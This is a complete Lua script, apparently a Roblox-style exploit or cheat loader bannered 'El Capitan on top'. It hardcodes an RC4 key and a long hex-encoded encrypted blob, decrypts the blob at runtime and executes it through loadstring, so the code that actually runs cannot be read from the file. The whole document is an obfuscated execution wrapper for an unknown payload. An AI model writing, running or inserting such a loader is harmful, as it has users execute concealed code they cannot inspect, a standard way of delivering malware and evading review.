--[[ ⚓ El Capitan on top ]]
local k="785f2dbadb082707b545667b13b6b51c38fccf58337d39a6a398131910050c4f"
local d="0b096cda9c2bc9bc553c3536544936904ea25b84ac19fa5069dab29ae88504e0c2e4bf271e69c3339f1792ec8b0bcfacea1432d1112890082aae15e795e29514eebe00c2a7529d4769ad777346a980384dff42ac6581fefd15cae7c0c4b110aa6279a2a9a04fa42a88b523f3cf91e75bc1020b00d8ffb0e324c4a9ddfa135706bb655f692210e9b1790cec5f97acf91c3f42dff86f9b4d714ad1f869a0fe623b59e5b228bd20cc37241da3a41758d13ad2ac1ab550283ae28f411380a1ad61268fb667c75700fa9479d0e142642fe59316a1c982a79f54925f38a3a2459681b4f1d48e37035b4d56f1fed787615abfbf00d417aa3ac2c997881cbbfb8a795b955ec07a7ddf3cd6df589da2eadd589295d6c8fae2038cea839bdd29e144f1a9fb970617fa2af4bdc9a90ca6c341ca87e8c8985ca6803f4043ed1d7b8fbfe328551c844f2d81bad3c1aa5de962d53ab1fb658c0b9b3a4e100aed2e516a2606456c44a3cb1ba6d41c3cda77f69fe15c1b81c226ede78ec134be8334bc7291ff85e012002dd3d6ab317b16d6cdc1836c0f9d2b41ecbc9a448a3bd2c109f9379db7523848b584afd6fa9b182653361733aaffecf714eca43b765ced3079d6168c7793061fdb1b72e58bfbaed1e8a08994f2aa8b634b34c7b9bc78ca342023a4a322692d100e7972ee9cc554c32922ff37aec65ccb889d9076d05faac779b541608f9c866f81b3543e122f778f956df706203015eabf193742eb23b15befb5c11201bc6f71de69b31dc1b1cd78cb59fc015003bb0e44bf46bc3129c75e85985bda6a2de0a688c4ea4aa7e51ec01b9f17ce28b2c089e7acabc63da213150af662dc4b38542f786293cb993ce59ca1d474db6c8f8fec0efb9ff0370696bc65d15dd7b256458645fd94a182876327855dced5f0a05a2fd777dc6e62efb0a6179eb166c7630a54c5ad71857b802960d8d335e18c57b318db2914c94cf42ab182051b04ed02092e72ea7cc2c8c9e55eb7a8806fe6ab7c118106f9a625d6388a12a9e84281fdad"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
